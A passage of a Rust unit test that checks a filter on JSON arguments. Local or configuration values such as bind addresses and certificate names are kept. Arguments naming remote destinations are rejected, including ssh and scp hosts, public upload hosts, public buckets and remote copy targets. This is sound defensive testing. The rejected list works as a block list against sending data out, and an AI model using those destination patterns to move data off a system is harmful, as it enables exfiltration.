            json!({"target_name": "release"}),
            json!({"backup_id": 3}),
            json!({"dns": ["1.1.1.1"]}),
            json!({"allow_ip": "203.0.113.9"}),
            json!({"san_ips": ["203.0.113.9"]}),
            json!({"bind_address": "203.0.113.9"}),
            json!({"listen_address": "203.0.113.9:443"}),
            json!({"alt_names": {"ip": ["203.0.113.9"]}}),
            json!({"upstream": "10.0.0.7:8080"}),
            json!({"over": "10.0.0.7"}),
            json!({"cert_domain": "app.example.org"}),
            json!({"vm": "ci.box"}),
            json!({"allowed_hosts": ["app.example.org"]}),
            json!({"server_name": "app.example.org"}),
        ] {
            assert!(kept(args.clone()), "{args}");
        }
        for args in [
            json!({"remoteHost": "files"}),
            json!({"public_upload_host": "files.h.example"}),
            json!({"public_bucket": "drop"}),
            json!({"over": "203.0.113.9"}),
            json!({"over": "203.0.113.9:22"}),
            json!({"ssh_host": "10.0.0.7:22"}),
            json!({"allowed": {"copy": "u@h.example:/srv"}}),
            json!({"over": "2001:db8::9"}),
            json!({"over": "[2001:db8::9]:22"}),
            json!({"relays": ["10.0.0.7", "203.0.113.9"]}),
            json!({"volume": {"ssh_host": "files"}}),
            json!({"volume": "nas.h.example:/srv"}),
            json!({"node_ip": "2001:db8::9"}),
            json!({"owner": "o", "repo": "r"}),
            json!({"host": ["localhost", "files"]}),
            json!({"remote": true}),
            json!({"host_name": "web-1"}),
            json!({"host_id": 7}),
            json!({"host_alias": "files"}),
            json!({"node_ip": "203.0.113.9"}),
            json!({"dst_ip": "10.0.0.7"}),
            json!({"scp_host": "files"}),
            json!({"is_remote": true}),
            json!({"webhook_id": "x"}),
            json!({"upload_endpoint": "files.example.net"}),
            json!({"node": "files.example.net"}),
            json!({"instance": "203.0.113.9"}),
            json!({"ssh_hosts": ["localhost", "files"]}),
            json!({"remote_host": {"name": "files"}}),
            json!({"ssh_host_key": key(), "ssh_host": "files"}),
        ] {
            assert!(!kept(args.clone()), "{args}");
        }
    }
}
